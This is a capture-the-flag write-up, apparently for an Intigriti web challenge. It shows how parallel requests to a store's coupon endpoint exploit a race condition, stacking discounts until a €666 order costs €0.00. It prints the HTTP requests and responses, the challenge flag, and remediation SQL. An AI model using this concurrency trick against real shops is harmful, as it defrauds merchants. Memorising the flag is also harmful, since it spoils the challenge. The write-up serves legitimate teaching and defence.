---
title: "Halloween Store — Race Condition in Coupon Logic"
slug: "halloween-store"
published: 2026-10-22
description: "A concurrency flaw in coupon validation let one discount code apply eight times, taking a €666 order to €0.00. Full request and response walkthrough, root cause and fix."
category: "CTF · Web"
tags: ["Intigriti", "Race condition", "Business logic", "TOCTOU", "Burp Suite"]
draft: false
---

## Overview

Halloween Store was the October 2026 Intigriti CTF challenge: a small e-commerce storefront with one expensive item and a wallet that could not cover it. The account started with **€66.00** in store credit. The only item worth buying, **The Midnight Collection**, cost **€666.00**.

The store offered two promotional codes. Even stacked, they left €333.00 to pay. Reusing a code sequentially returned `409 Conflict`. Sending the same requests in parallel did not.

This writeup walks through the API mapping, the sequential behaviour, the parallel burst that zeroed the cart, and the missing atomicity behind it.

| Field | Detail |
|---|---|
| **Target** | `challenge-1026.challenges.intigriti.io/challenge` |
| **Product** | The Midnight Collection (`midnight-vault`) — `66600` cents |
| **Starting credit** | `6600` cents (€66.00) |
| **Class** | Race condition / TOCTOU (CWE-367) |
| **Result** | `€0.00` checkout, flag captured |

> [!NOTE]
> Every amount in the API is an integer number of cents: `66600` is €666.00. This avoids floating-point rounding errors in currency calculations.

## Mapping the application

The challenge presented a storefront with a session, a cart, two coupons and a checkout. Reading `/static/js/app.js` and watching the requests the page made exposed the API surface:

| Method | Endpoint | Purpose |
|---|---|---|
| `GET` | `/api/session` | Session state and credit balance |
| `GET` | `/api/products` | Catalogue, prices, availability |
| `GET` | `/api/cart` | Items, applied promotions, totals |
| `POST` | `/api/cart/items` | Add a product to the cart |
| `POST` | `/api/cart/coupon` | Apply a promotion code |
| `POST` | `/api/cart/coupon/remove` | Remove a promotion code |
| `POST` | `/api/newsletter` | Subscribe an email, receive a code |
| `POST` | `/api/checkout` | Place the order |

Adding `midnight-vault` to the cart produced the baseline state:

- Subtotal `66600`, discount `0`, total `66600`
- Credit `6600`
- `canCheckout: false`

The gap was `60000` cents — exactly €600.00.

## Testing the coupons sequentially

Two codes were available:

1. **`NIGHT20`** — advertised on the storefront banner, 20% off.
2. **`NEWS30`** — returned by `POST /api/newsletter`, 30% off.

Applying `NIGHT20` in Burp Suite Repeater showed how the discount was calculated:

```http
POST /api/cart/coupon HTTP/2
Host: challenge-1026.challenges.intigriti.io
Cookie: session=<REDACTED>
Content-Type: application/json

{"code":"NIGHT20"}
```

```json
{
  "ok": true,
  "message": "20% promotion applied.",
  "cart": {
    "items": [
      {
        "id": "midnight-vault",
        "name": "The Midnight Collection",
        "subtitle": "One box. Made only once.",
        "price": 66600,
        "quantity": 1,
        "lineTotal": 66600
      }
    ],
    "itemCount": 1,
    "subtotal": 66600,
    "discount": 13320,
    "total": 53280,
    "credit": 6600,
    "canCheckout": false,
    "promotions": [
      {
        "code": "NIGHT20",
        "percent": 20,
        "amount": 13320,
        "count": 1
      }
    ]
  }
}
```

The discount is taken from the subtotal, not from the running total:

`66,600 × 0.20 = 13,320 cents` (€133.20), leaving `66,600 − 13,320 = 53,280 cents` (€532.80).

### Stacking both codes

`NEWS30` was also accepted on the same cart. Each promotion was calculated against the original subtotal:

- `NIGHT20`: `66,600 × 0.20 = 13,320` cents (€133.20)
- `NEWS30`: `66,600 × 0.30 = 19,980` cents (€199.80)
- Combined: `33,300` cents (€333.00)
- Remaining: `66,600 − 33,300 = 33,300` cents (€333.00)

| Cart attribute | Initial | After `NIGHT20` | After both |
|---|---:|---:|---:|
| Subtotal | €666.00 | €666.00 | €666.00 |
| `NIGHT20` discount | €0.00 | €133.20 | €133.20 |
| `NEWS30` discount | €0.00 | €0.00 | €199.80 |
| Total discount | €0.00 | €133.20 | €333.00 |
| Payable total | €666.00 | €532.80 | €333.00 |
| Available credit | €66.00 | €66.00 | €66.00 |
| `canCheckout` | `false` | `false` | `false` |

Both legitimate codes still left €267.00 more than the account held.

### Replaying a code is rejected

Each promotion carried an explicit usage counter:

```json
"promotions": [
  { "code": "NIGHT20", "percent": 20, "amount": 13320, "count": 1 },
  { "code": "NEWS30", "percent": 30, "amount": 19980, "count": 1 }
]
```

Submitting `NEWS30` a second time, sequentially, returned:

```http
HTTP/2 409 Conflict
Date: Thu, 22 Oct 2026 19:03:50 GMT
Content-Type: application/json; charset=utf-8
Content-Length: 81
Server: istio-envoy
Cache-Control: no-store
X-Envoy-Upstream-Service-Time: 9

{"ok":false,"error":"coupon_already_applied","message":"Coupon already applied."}
```

So the duplicate check existed and worked — as long as requests arrived one at a time.

## Breaking it with concurrency

The remaining question was what happened between the check and the write. If the server read the promotion state, validated it, and only then incremented the counter, two requests arriving close together could both pass validation before either write landed.

### Sequential versus parallel

Sending the same requests through Burp Suite Repeater's **Send group in parallel** changed the outcome:

- **Sequential:** first request `200 OK` with `count: 1`; the repeat is evaluated against the updated cart and rejected with `409 Conflict`.
- **Parallel:** multiple requests return `200 OK`, and the promotion counters climb past their intended limit.

The HTTP evidence shows the inconsistency. It does not reveal the exact backend scheduling, only that validation and state update were not atomic.

Requests were grouped in Repeater and sent in parallel. One of the responses showed both codes applied multiple times:

```json
{
  "message": "30% promotion applied.",
  "cart": {
    "items": [
      {
        "id": "midnight-vault",
        "name": "The Midnight Collection",
        "subtitle": "One box. Made only once.",
        "description": "Our numbered Halloween archive: rare fruit jellies, black cocoa truffles and hand-wrapped midnight caramels in a keepsake chest.",
        "price": 66600,
        "weight": "2.4 kg",
        "category": "Gift boxes",
        "image": 5,
        "badge": "Only one available",
        "quantity": 1,
        "lineTotal": 66600
      }
    ],
    "itemCount": 1,
    "subtotal": 66600,
    "discount": 66600,
    "total": 0,
    "credit": 6600,
    "canCheckout": true,
    "promotions": [
      {
        "code": "NEWS30",
        "percent": 30,
        "amount": 59940,
        "count": 3
      },
      {
        "code": "NIGHT20",
        "percent": 20,
        "amount": 26640,
        "count": 2
      }
    ]
  }
}
```

In that response:

- `NEWS30` had been applied 3 times: `3 × 19,980 = 59,940` cents.
- `NIGHT20` had been applied 2 times: `2 × 13,320 = 26,640` cents.
- The nominal total was `86,580` cents (€865.80).
- The server clamped the discount to the subtotal, setting `discount` and `total` to `66600` and `0`, and `canCheckout` to `true`.

### Final cart state

After the full burst, `GET /api/cart` showed both counters at 8:

```http
GET /api/cart HTTP/2
Host: challenge-1026.challenges.intigriti.io
Cookie: session=<REDACTED>
```

```json
{
  "ok": true,
  "cart": {
    "items": [
      {
        "id": "midnight-vault",
        "name": "The Midnight Collection",
        "price": 66600,
        "quantity": 1,
        "lineTotal": 66600
      }
    ],
    "itemCount": 1,
    "subtotal": 66600,
    "discount": 66600,
    "total": 0,
    "credit": 6600,
    "canCheckout": true,
    "promotions": [
      {
        "code": "NEWS30",
        "percent": 30,
        "amount": 159840,
        "count": 8
      },
      {
        "code": "NIGHT20",
        "percent": 20,
        "amount": 106560,
        "count": 8
      }
    ]
  }
}
```

The arithmetic behind that state:

| Promotion | Redemptions | Calculation | Nominal value |
|---|---:|---|---:|
| `NEWS30` | 8 | `8 × 19,980` | `159,840` cents (€1,598.40) |
| `NIGHT20` | 8 | `8 × 13,320` | `106,560` cents (€1,065.60) |
| Combined | 16 | `159,840 + 106,560` | `266,400` cents (€2,664.00) |

The backend prevented a negative total by clamping the discount to the original subtotal:

`discount = min(266,400, 66,600) = 66,600 cents`

`66,600 − 66,600 = 0 cents`

That is €0.00 payable — comfortably inside the €66.00 credit balance, so `canCheckout` flipped to `true`.

## Checkout

With the cart in that state, checkout was a single empty `POST`:

```http
POST /api/checkout HTTP/2
Host: challenge-1026.challenges.intigriti.io
Cookie: session=<REDACTED>
Content-Type: application/json

{}
```

```json
{
  "ok": true,
  "receipt": {
    "orderId": "BLE-5A4FC66A71",
    "paid": 0,
    "credit": 6600,
    "message": "Your order is confirmed and being prepared.",
    "flag": "INTIGRITI{094638e6-ba2f-4c50-8bb4-41ced0d5debd}"
  }
}
```

The receipt confirmed order `BLE-5A4FC66A71`, `0` cents paid, and the full `6600` credit still available. The confirmation modal in the UI returned the same flag.

```text
INTIGRITI{094638e6-ba2f-4c50-8bb4-41ced0d5debd}
```

## Root cause

The observable facts are narrow:

- Sequentially, a duplicate coupon is rejected with `409 Conflict`.
- Concurrently, the same requests succeed and increment the counters beyond the intended limit.

That pattern is consistent with a **time-of-check to time-of-use** race. Multiple execution contexts can read the promotion state, confirm the coupon is not yet applied, and then all commit an update. The duplicate check is correct in isolation; it is simply not atomic with the write it protects.

The exact internal sequence — locks, transaction isolation, in-memory state — cannot be determined from the responses alone.

## Remediation

The fix is to make validation and application a single operation, then enforce the rule again at the data layer.

### 1. Validate and apply atomically

Do not read eligibility in one step and update the cart in another. The check and the increment must share a transaction or a single atomic operation (for example, a conditional update that only succeeds if the coupon is unused).

### 2. Serialise per-cart writes

In a relational database, take an exclusive row lock on the cart for the duration of the coupon evaluation:

```sql
BEGIN TRANSACTION;

SELECT *
FROM carts
WHERE id = :cart_id
FOR UPDATE;

-- Validate the coupon against the locked state, then update.
UPDATE carts
SET discount = :discount, total = :total
WHERE id = :cart_id;

COMMIT;
```

Optimistic locking — a version column checked on write — achieves the same result by aborting conflicting updates instead of blocking them.

### 3. Enforce the rule in the schema

Store applied promotions in their own table with a unique key. The database then rejects the duplicate no matter how the application is scheduled:

```sql
CREATE TABLE cart_coupons (
    cart_id UUID REFERENCES carts(id),
    coupon_code VARCHAR(32),
    applied_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    PRIMARY KEY (cart_id, coupon_code)
);
```

A concurrent insert of the same `(cart_id, coupon_code)` pair fails on the primary key, which is exactly the intended business rule.

### 4. Recalculate at checkout

Never trust totals stored in a client-accessible cart. At checkout, recalculate line items and discounts from source data, re-validate promotion eligibility, and reject the order if the payable amount does not match the server's own calculation.

## Takeaways

| | Sequential | Concurrent |
|---|---|---|
| Duplicate coupon | `409 Conflict` | `200 OK` |
| `NIGHT20` count | 1 | 8 |
| `NEWS30` count | 1 | 8 |
| Discount | €333.00 | €666.00 (clamped) |
| Payable | €333.00 | **€0.00** |
| Checkout | Blocked | **Completed** |

A duplicate check is only as strong as the moment it runs. If any part of the flow — validation, counter increment, total recalculation — can interleave with another request, the limit is a suggestion. Test business rules with concurrency, and enforce them where the writes actually happen.
